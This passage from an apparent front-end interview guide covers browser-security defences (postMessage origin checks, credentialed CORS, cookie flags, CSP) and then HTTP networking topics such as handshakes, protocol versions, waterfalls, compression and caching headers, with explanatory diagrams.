`window.postMessage` is the *sanctioned* channel across the SOP wall between windows/iframes/workers — but it's only safe if you validate both directions:

```javascript
// Sender — always target a specific origin, never '*'
frame.contentWindow.postMessage(data, 'https://widget.example');

// Receiver — always verify the sender's origin before trusting data
window.addEventListener('message', (e) => {
  if (e.origin !== 'https://widget.example') return;  // critical check
  handle(e.data);
});
```

Two common bugs: sending with `'*'` as targetOrigin (any window can read it) and, worse, **not checking `e.origin`** on receipt (any site can message you and you'd trust it). Treat incoming `e.data` as untrusted input regardless.

### Q15. Why is `Access-Control-Allow-Origin: *` dangerous on a credentialed API?

Two problems:

1. **Spec-forbidden with credentials** — the browser rejects a credentialed response if the server answered `*`; it must echo the exact requesting origin. So `*` simply won't work for cookie-authed endpoints.
2. **Over-exposure if you "fix" it wrong** — if you reflect *any* origin back unconditionally (echoing `Origin` without an allowlist) plus `Allow-Credentials: true`, you've effectively let every site read authenticated responses — a data-leak hole.

Correct approach: maintain a server-side **allowlist** of trusted origins, echo only matching ones, and send `Allow-Credentials: true` only for those. Reserve `*` for genuinely public, non-credentialed resources (e.g. a public CDN/JSON endpoint).

### Q16. Design the browser-side defences for a page with authenticated, state-changing actions.

Layer them — each addresses a distinct risk (defence in depth):

- **Session token** → `HttpOnly; Secure; SameSite=Lax` (or `Strict`) cookie: unreadable by XSS, not sent cross-site, HTTPS-only. (Storage topic.)
- **XSS** → context-aware output encoding + a strict **CSP** with nonces and no `'unsafe-inline'`; avoid `innerHTML` sinks.
- **CSRF** → `SameSite` cookie *plus* an anti-CSRF token (double-submit or synchroniser) for state-changing POSTs; verify `Origin`.
- **Clickjacking** → `frame-ancestors 'none'` (and `X-Frame-Options: DENY`).
- **Third-party scripts** → **SRI** hashes + `crossorigin`; minimise how many you load.
- **Transport** → HTTPS everywhere, `upgrade-insecure-requests`, HSTS (server-set) so there's no HTTP downgrade.
- **Untrusted embeds** → `iframe sandbox` with least privilege.

The interview point isn't reciting headers — it's pairing each *risk* with its *specific* browser mitigation and showing you never rely on a single control. Cross-reference the Security primer for the server-side half (hashing, TLS config, auth).
## HTTP & Networking from the Browser

### Summary

**What this topic covers**

How the browser actually talks to the network, and how that shapes front-end performance. This is the browser's view of HTTP — not the wire-level packet mechanics (that's the Networking primer's job, cross-ref it for TCP/TLS/QUIC internals) but the layer a front-end engineer tunes: **the request sequence** (DNS → TCP → TLS → HTTP), **connection reuse** and keep-alive, the **HTTP/1.1 vs HTTP/2 vs HTTP/3** version differences and how each changes your bundling and loading strategy, **request waterfalls** and how to flatten them, HTTP **methods and status codes** at a glance, and the response headers that drive caching (`Cache-Control`, `ETag`) and payload size (gzip/brotli). The 16 questions here connect "what the network does" to "what you should do about it in the front end." Where caching gets deep it hands off to the Browser Caching topic; where loading strategy gets deep it hands off to Web Performance — Loading.

**Mental model**

Every asset on a page — HTML, CSS, JS, fonts, images, API calls — is a separate HTTP request, and each request costs a round trip (or several) before the first byte arrives. Think of a page load as a **dependency graph of requests over time**: the browser can only fetch what it has discovered, and it discovers most sub-resources by parsing the HTML and CSS it already downloaded. That's why the shape of your load is a *waterfall* — later requests wait on earlier ones. The two levers you control are (1) **how many requests can happen at once** (bounded by the HTTP version and connection limits) and (2) **how early each request starts** (bounded by discovery — hence preload/preconnect hints). Under HTTP/1.1 the browser opens ~6 connections per origin and each carries one request at a time, so you bundled aggressively and sharded domains. Under HTTP/2 one connection multiplexes everything, so bundling matters less and can even hurt. Get this graph-over-time picture and every perf tactic — bundling, hints, CDNs, caching — becomes obvious.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 335" role="img" aria-label="A serialized waterfall where the font waits for CSS which waits for HTML, against a flattened one where preload starts them together" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Start requests before discovery</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="48" text-anchor="start">Serialized: each waits for its parent</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="71" text-anchor="start">HTML</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="56" y="58" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="95" text-anchor="start">CSS</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="146" y="82" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="119" text-anchor="start">JS</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="146" y="106" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="242" y="119" text-anchor="start">found in HTML</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="143" text-anchor="start">font</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="236" y="130" width="70" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="312" y="143" text-anchor="start">found in CSS</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="146,60 146,124"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="236,84 236,148"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="180" text-anchor="start">Flattened: hinted, so they overlap</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="203" text-anchor="start">HTML</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="56" y="190" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="227" text-anchor="start">CSS</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="66" y="214" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="162" y="227" text-anchor="start">preload</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="251" text-anchor="start">JS</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="66" y="238" width="90" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="162" y="251" text-anchor="start">defer</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="275" text-anchor="start">font</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="66" y="262" width="70" height="18" rx="4"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="142" y="275" text-anchor="start">preload</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="56,308 382,308"/>
  <path fill="currentColor" fill-opacity=".8" d="M390,308L382,312.5L382,303.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="223" y="324" text-anchor="middle">time</text>
  <polyline stroke="var(--accent)" stroke-width="1.6" stroke-dasharray="4 3" fill="none" points="306,150 306,306"/>
  <polyline stroke="var(--accent)" stroke-width="1.6" stroke-dasharray="4 3" fill="none" points="156,282 156,306"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="302,296 168,296"/>
  <path fill="var(--accent)" d="M160,296L168,291.5L168,300.5Z"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="246" y="289" text-anchor="middle">time saved</text>
</svg>
```

**Key terms**

- **Round trip (RTT)** — one there-and-back to the server; latency, not bandwidth, dominates most page loads.
- **DNS resolution** — hostname → IP; a lookup that itself costs a round trip unless cached.
- **TCP handshake** — SYN/SYN-ACK/ACK, one RTT before any data.
- **TLS handshake** — encryption setup, 1–2 extra RTTs (1 with TLS 1.3, 0 on resumption).
- **Head-of-line (HOL) blocking** — one stalled request blocks others behind it; at the HTTP layer in H1, at the TCP layer in H2.
- **Multiplexing** — many concurrent requests interleaved over one connection (HTTP/2+).
- **Keep-alive / connection reuse** — reusing an open TCP+TLS connection for later requests, skipping the handshakes.
- **Request waterfall** — sequential dependency chain of requests where each starts only after a parent finishes.
- **`Cache-Control` / `ETag`** — response headers governing whether and how a response is reused (see Browser Caching).
- **Content-Encoding** — gzip/brotli compression of the response body.
- **Conditional request** — `If-None-Match`/`If-Modified-Since` → `304 Not Modified`, revalidation without re-download.
- **Origin** — scheme + host + port; connection pools and CORS are per-origin.

**Why interviewers ask this**

Front-end performance lives or dies on the network, and "I minified my JS" is a junior answer. A senior candidate can trace a slow page to *when requests start and how many run in parallel*, name the handshakes a first request pays, and explain why the same bundle strategy that helped on HTTP/1.1 hurts on HTTP/2. Interviewers use this to separate people who read a Lighthouse score from people who can read a **waterfall chart in DevTools** and say "these three requests are serialized because B is discovered inside A — preload B." The version-differences question (H1 vs H2 vs H3) is a favourite because it forces you to connect protocol mechanics to concrete front-end decisions (bundling, domain sharding, `preconnect`), which is exactly the reasoning senior FE work requires.

**Common confusions**

- "HTTP/2 makes bundling pointless" — it makes *aggressive* bundling less necessary, but one giant bundle still blocks caching and parsing; the answer is *reasonable* splitting, not zero bundles.
- "HTTP/2 fixed head-of-line blocking" — it fixed it at the HTTP layer, but a lost TCP packet still stalls every stream (TCP-level HOL). Only HTTP/3 over QUIC fixes that.
- "A 304 means no request was made" — a 304 *is* a full round trip; the body is skipped, not the request. `Cache-Control: max-age` avoids the request entirely.
- "GET and POST differ only in where the data goes" — they differ in **semantics**: GET is safe/idempotent/cacheable, POST is none of those. That difference drives caching and reton safety.
- "More connections = faster" — beyond ~6 the browser throttles, and each new connection re-pays DNS/TCP/TLS. Reuse beats parallelism.

**What follows from this topic**

The caching headers introduced here (`Cache-Control`, `ETag`, `304`) get a full treatment in **Browser Caching** — this topic is *when the request happens*, that one is *whether it happens at all*. The waterfall-flattening tactics (preload, preconnect, code splitting) are the substance of **Web Performance — Loading**. The origin/CORS boundary connects to **Browser Security**, and the wire-level TCP/TLS/QUIC mechanics live in the **Networking** primer — come here for the browser's angle, go there for the packets.

### Q1. Walk through everything that happens between typing a URL and the first byte of HTML arriving.

For a fresh connection, the browser pays four stages in order, each costing at least one round trip:

```
DNS      TCP        TLS         HTTP
lookup → handshake → handshake → request → first byte (TTFB)
 ~1 RTT   1 RTT      1–2 RTT               response
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 290" role="img" aria-label="DNS, TCP and TLS each take a round trip before the request for the HTML goes out" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A cold connection, one round trip at a time</text>
  <rect x="96" y="30" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="141.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Browser</text>
  <rect x="286" y="30" width="100" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="336.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Network</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="141.0,58.0 141.0,252.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="336.0,58.0 336.0,252.0"/>
  <text x="238" y="75" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">where is this host?</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="141.0,80.0 329.0,80.0"/>
  <path d="M336.0,80.0L329.0,84.0L329.0,76.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="238" y="98" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">IP address</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="336.0,103.0 148.0,103.0"/>
  <path d="M141.0,103.0L148.0,99.0L148.0,107.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="130" y="96" text-anchor="end" font-size="12.5" font-weight="600" fill="currentColor">DNS</text>
  <text x="238" y="122" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SYN</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="141.0,127.0 329.0,127.0"/>
  <path d="M336.0,127.0L329.0,131.0L329.0,123.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="238" y="145" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SYN-ACK</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="336.0,150.0 148.0,150.0"/>
  <path d="M141.0,150.0L148.0,146.0L148.0,154.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="130" y="143" text-anchor="end" font-size="12.5" font-weight="600" fill="currentColor">TCP</text>
  <text x="238" y="169" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">keys and cipher</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="141.0,174.0 329.0,174.0"/>
  <path d="M336.0,174.0L329.0,178.0L329.0,170.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="238" y="192" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">agreed</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="336.0,197.0 148.0,197.0"/>
  <path d="M141.0,197.0L148.0,193.0L148.0,201.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="130" y="190" text-anchor="end" font-size="12.5" font-weight="600" fill="currentColor">TLS</text>
  <text x="238" y="216" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">GET /</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="141.0,221.0 329.0,221.0"/>
  <path d="M336.0,221.0L329.0,225.0L329.0,217.0Z" fill="var(--accent)"/>
  <text x="238" y="239" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">first byte</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="336.0,244.0 148.0,244.0"/>
  <path d="M141.0,244.0L148.0,240.0L148.0,248.0Z" fill="var(--accent)"/>
  <text x="130" y="237" text-anchor="end" font-size="12.5" font-weight="600" fill="var(--accent)">HTTP</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="82.0,74.0 74.0,74.0 74.0,202.0 82.0,202.0"/>
  <text x="66" y="122" text-anchor="end" font-size="11" fill="currentColor" fill-opacity=".85">preconnect</text>
  <text x="66" y="137" text-anchor="end" font-size="11" fill="currentColor" fill-opacity=".85">does these</text>
  <text x="66" y="152" text-anchor="end" font-size="11" fill="currentColor" fill-opacity=".85">early</text>
  <text x="200" y="265" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Later requests to the same origin reuse the connection</text>
  <text x="200" y="282" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">and go straight to HTTP. Shown with one-trip TLS 1.3.</text>
</svg>
```

1. **DNS** — resolve the hostname to an IP. Cached at the OS/browser level after the first lookup; otherwise a query to a resolver (its own round trip).
2. **TCP handshake** — SYN → SYN-ACK → ACK, one RTT, establishes the connection.
3. **TLS handshake** — negotiate cipher and keys. TLS 1.3 is one RTT; resumption can be zero. This is why HTTPS on a cold connection is slower than HTTP.
4. **HTTP request/response** — the browser sends `GET / HTTP/2`, the server processes and replies. The gap until the first response byte is **TTFB (Time To First Byte)**.

The practical lesson: the *first* request to any new origin pays DNS + TCP + TLS before any HTML moves. That's why `preconnect` to a critical third-party origin (a CDN, an API host) is a cheap win — it warms those three stages ahead of time. Every subsequent request to the same origin reuses the connection and skips straight to step 4.

### Q2. Compare HTTP/1.1, HTTP/2, and HTTP/3. How does each change your front-end strategy?

| | HTTP/1.1 | HTTP/2 | HTTP/3 |
|---|---|---|---|
| Transport | TCP | TCP | QUIC (over UDP) |
| Concurrency | ~6 conns/origin, 1 request each | 1 conn, multiplexed streams | 1 conn, multiplexed streams |
| HOL blocking | Yes, at HTTP layer | Fixed at HTTP layer; still at TCP layer | None (per-stream, no TCP HOL) |
| Headers | Plaintext, repeated | HPACK compression | QPACK compression |
| Handshake | TCP + TLS separate | TCP + TLS | QUIC folds transport + TLS (0–1 RTT) |
| Server push | No | Yes (now deprecated) | No |

**HTTP/1.1** — only ~6 parallel requests per origin, each connection strictly one-at-a-time. FE tactics born here: **bundle aggressively** (fewer requests), **sprite images**, **inline critical assets**, **shard across domains** to get more than 6 connections. Head-of-line blocking means one slow response stalls the queue behind it.

**HTTP/2** — a single connection multiplexes unlimited streams, and headers are compressed. This *inverts* the old advice: **domain sharding hurts** (splits the multiplexed connection), and **over-bundling hurts** (one changed byte busts the cache for the whole bundle). Ship more, smaller, cacheable chunks. The catch: it still runs on TCP, so a single lost packet stalls *every* stream (TCP-level HOL blocking).

**HTTP/3** — runs over QUIC (on UDP), giving independent streams so a lost packet only stalls its own stream. Faster connection setup (transport + TLS in one). Same FE strategy as H2, with better behaviour on lossy/mobile networks.

The through-line: know your protocol before optimizing. Bundling and sharding are H1 tactics; on H2/H3 you split more and lean on `preconnect`/`preload` instead.

### Q3. What is a request waterfall and how do you flatten one?

A **waterfall** is the sequential dependency chain where each request can only start after the browser *discovers* it, and discovery usually requires downloading and parsing a parent resource first.

```
Serialized (slow):
HTML  ├────────┤
CSS            ├────────┤        (found in <link>)
font                    ├──────┤ (found in CSS url())
JS             ├────────┤        (found in <script>)

Flattened (fast):
HTML  ├────────┤
CSS   ├────────┤   preload
font  ├──────┤     preload
JS    ├────────┤   defer
```

The killer case is a *chain*: HTML → CSS → font, or JS → fetch config → fetch data. Each link adds a full round trip. To flatten:

- **`<link rel="preload">`** the resources you know you'll need but that are buried deep (fonts referenced in CSS, a hero image, a critical script) so the browser fetches them immediately instead of after discovery.
- **`<link rel="preconnect">`** to origins you'll hit (API host, CDN) to pre-warm DNS/TCP/TLS.
- **Parallelize data fetches** — if two API calls don't depend on each other, fire them together (`Promise.all`) instead of awaiting one then the other. Sequential `await`s are the JS equivalent of a waterfall.
- **Move discovery earlier** — inline critical CSS so there's no CSS round trip before first paint; put `<link>`/`preload` high in `<head>`.

Reading the DevTools Network waterfall and spotting the staircase pattern (each bar starting where the previous ends) is the core diagnostic skill.

### Q4. What does connection reuse / keep-alive buy you, and how do you take advantage of it?

Every new connection to an origin pays DNS + TCP + TLS before any data. **Keep-alive** holds the TCP (and TLS session) open after a response so the next request to the same origin skips straight to sending the HTTP request — often saving 2–3 round trips per asset.

Under HTTP/1.1 the browser keeps a pool of ~6 connections per origin alive and cycles requests through them. Under HTTP/2+ a *single* long-lived connection carries everything multiplexed, so reuse is even more valuable.

FE implications:
- **Serve assets from as few origins as possible** so connections are reused rather than re-established. This is exactly why HTTP/2 domain sharding backfires.
- **`preconnect`** to a critical cross-origin host warms the connection so the *first* real request to it doesn't pay the handshakes.
- Beware third-party origins: each one (analytics, fonts, ads) is a fresh DNS+TCP+TLS bill. Consolidate or `preconnect` the ones on the critical path.

### Q5. Give a quick map of HTTP methods and the status codes a front-end engineer must know.

**Methods** (the ones you use):
- **GET** — read; safe, idempotent, cacheable. No body.
- **POST** — create/submit; not safe, not idempotent, not cacheable by default.
- **PUT** — replace; idempotent.
- **PATCH** — partial update; not guaranteed idempotent.
- **DELETE** — remove; idempotent.
- **HEAD** — like GET, headers only. **OPTIONS** — used by CORS preflight.

"Safe" = no side effects (so the browser/proxy may prefetch it). "Idempotent" = repeating it has the same effect as doing it once (so it's retry-safe). That's why you never make a GET mutate data.

**Status codes**:
- **200** OK, **201** Created, **204** No Content.
- **301** Moved Permanently, **302/307** temporary redirect, **304** Not Modified (revalidation hit — see caching).
- **400** Bad Request, **401** Unauthorized (not authenticated), **403** Forbidden (authenticated, not allowed), **404** Not Found, **409** Conflict, **429** Too Many Requests (rate limited).
- **500** Internal Server Error, **502** Bad Gateway, **503** Service Unavailable, **504** Gateway Timeout.

The 401-vs-403 and 301-vs-302 distinctions, plus knowing 304 is a *revalidation success*, are the ones interviewers probe.

### Q6. What is head-of-line blocking, and at which layer does each HTTP version suffer it?

**Head-of-line (HOL) blocking** is when the first item in a queue stalls everything behind it, even though the later items are ready.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 300" role="img" aria-label="On HTTP/1.1 requests queue, on HTTP/2 a lost packet stalls all streams, on HTTP/3 only its own" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Head-of-line blocking: who waits?</text>
  <text x="14" y="40" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP/1.1: one request at a time per connection</text>
  <rect x="14" y="48" width="214" height="24" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="121.0" y="64.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">#1, slow</text>
  <rect x="232" y="48" width="74" height="24" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="269.0" y="64.2" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">#2 waited</text>
  <rect x="310" y="48" width="76" height="24" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="348.0" y="64.2" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">#3 waited</text>
  <text x="14" y="100" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP/2: A loses a packet, every stream waits</text>
  <text x="22" y="122" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="38" y="108" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="152" y="108" width="110" height="19" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3"/>
  <text x="207.0" y="121.7" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">waits</text>
  <rect x="266" y="108" width="120" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="146" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <rect x="38" y="132" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="152" y="132" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="207.0" y="145.7" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">waits</text>
  <rect x="266" y="132" width="120" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="170" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <rect x="38" y="156" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="152" y="156" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="207.0" y="169.7" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">waits</text>
  <rect x="266" y="156" width="120" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="14" y="204" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP/3: A loses a packet, only A waits</text>
  <text x="22" y="226" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="38" y="212" width="110" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="152" y="212" width="110" height="19" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3"/>
  <text x="207.0" y="225.7" text-anchor="middle" font-size="11" fill="currentColor" fill-opacity=".85">waits</text>
  <rect x="266" y="212" width="120" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="250" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <rect x="38" y="236" width="348" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="22" y="274" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <rect x="38" y="260" width="348" height="19" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200" y="294" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TCP delivers in order. QUIC orders each stream on its own.</text>
</svg>
```

- **HTTP/1.1 — HTTP-layer HOL.** A connection handles one request at a time. If request #1's response is slow, requests #2–6 on that connection wait. The browser mitigates with ~6 parallel connections, but that's a hard ceiling.
- **HTTP/2 — TCP-layer HOL.** Multiplexing removes HOL blocking *at the HTTP layer* — many streams share one connection and interleave freely. But they all ride one TCP stream, and TCP guarantees in-order delivery, so a single **lost packet** forces every multiplexed stream to wait for the retransmit. On a clean network you never notice; on a lossy mobile link it bites.
- **HTTP/3 — solved.** QUIC gives each stream independent delivery, so a lost packet only stalls its own stream. This is the whole reason HTTP/3 exists — moving off TCP to kill transport-level HOL blocking.

The interview point: HTTP/2 didn't *eliminate* HOL blocking, it moved it down a layer. Only HTTP/3/QUIC removes it end to end.

### Q7. How do gzip and brotli compression fit in, and what should the front end compress?

Servers compress text responses and advertise it via `Content-Encoding`; the browser sends `Accept-Encoding: gzip, br` and decompresses transparently.

- **gzip** — universal, fast, good ratio. The safe default.
- **brotli (`br`)** — better ratio than gzip (often 15–25% smaller on JS/CSS/HTML), especially at high compression levels for static assets compressed once at build time. Now broadly supported.

What to compress: **text-based assets** — HTML, CSS, JS, JSON, SVG. These shrink dramatically because they're repetitive.

What *not* to compress: already-compressed binaries — JPEG/PNG/WebP images, WOFF2 fonts (WOFF2 is already brotli-compressed internally), video. Re-compressing them wastes CPU for near-zero gain.

FE angle: compression is mostly a server/CDN config, but you should verify it's on (check `Content-Encoding` in DevTools) — an uncompressed 300KB JS bundle is a common, invisible perf regression. Precompress static assets with brotli at build time so the server serves them without runtime CPU cost.

### Q8. `Cache-Control` and `ETag` set the stage — what's the front-end takeaway before we go deep on caching?

Two response headers decide whether a repeat request even happens:

- **`Cache-Control`** — the primary lever. `max-age=31536000` says "reuse this for a year without asking." `no-cache` says "you may store it, but revalidate before using." `no-store` says "never store it."
- **`ETag`** — a content fingerprint. On a revalidation the browser sends `If-None-Match: "<etag>"`; if unchanged the server replies **304 Not Modified** with an empty body, saving the download but not the round trip.

The front-end pattern that falls out of this: **hash your filenames** (`app.a1b2c3.js`) and serve them with `Cache-Control: max-age=31536000, immutable`. The content hash *is* the cache key, so you get permanent caching and instant cache-busting on change — a new build produces a new filename. The HTML that references those files stays short-lived or `no-cache` so new hashes are picked up. This is the whole story compressed; the Browser Caching topic expands each piece.

### Q9. You see a chain of three serialized requests in the Network panel. Diagnose and fix.

A serialized chain looks like a staircase: request B starts exactly where A ends, C where B ends. That's a **discovery dependency** — the browser didn't know it needed B until it finished parsing A.

Diagnosis steps:
1. **Read the Initiator column** in DevTools — it tells you what triggered each request. If `font.woff2` was initiated by `styles.css`, and `styles.css` by the HTML, that's your chain.
2. **Classify the chain.** Common ones: HTML → CSS → font/background-image; HTML → JS → `fetch('/config')` → `fetch('/data')`; HTML → framework JS → lazy chunk.

Fixes by type:
- **Asset chains** (font/image inside CSS): `<link rel="preload" as="font" href="/font.woff2" crossorigin>` in the HTML so the font fetch starts alongside the CSS, not after it.
- **Data chains** (fetch after fetch): if the second call doesn't depend on the first's result, run them in parallel with `Promise.all`. If it does depend, consider a single combined endpoint (BFF) so one round trip returns both.
- **Code chains** (lazy chunk after main bundle): `<link rel="modulepreload">` the chunk you know the route needs.

The meta-fix is always the same: **make the browser discover the resource earlier** so its request overlaps rather than follows.

### Q10. Why did HTTP/2 make domain sharding and aggressive bundling counterproductive?

Both were **HTTP/1.1 workarounds** for its ~6-connections-per-origin, one-request-per-connection limit.

- **Domain sharding** — serving assets from `static1.example.com`, `static2.example.com`, etc., tricked the browser into opening 6 connections *per shard*, getting past the parallelism cap. Under HTTP/2, one connection multiplexes everything, so sharding *splits* that single efficient connection into several, each re-paying DNS/TCP/TLS and losing shared prioritization and header compression. Net negative.
- **Aggressive bundling** — concatenating everything into one JS file minimized the request count when requests were expensive. Under HTTP/2 requests are cheap (multiplexed), so a giant bundle mostly hurts: one changed line busts the cache for the entire file, and the browser must parse/execute the whole thing before anything runs. Splitting into route-level chunks means unchanged chunks stay cached across deploys and only what's needed loads.

The rule: **optimize for caching and parse cost on H2/H3, not for request count.** Ship several right-sized, content-hashed chunks and let multiplexing handle concurrency.

### Q11. What is TTFB, what drives it, and is it a front-end problem?

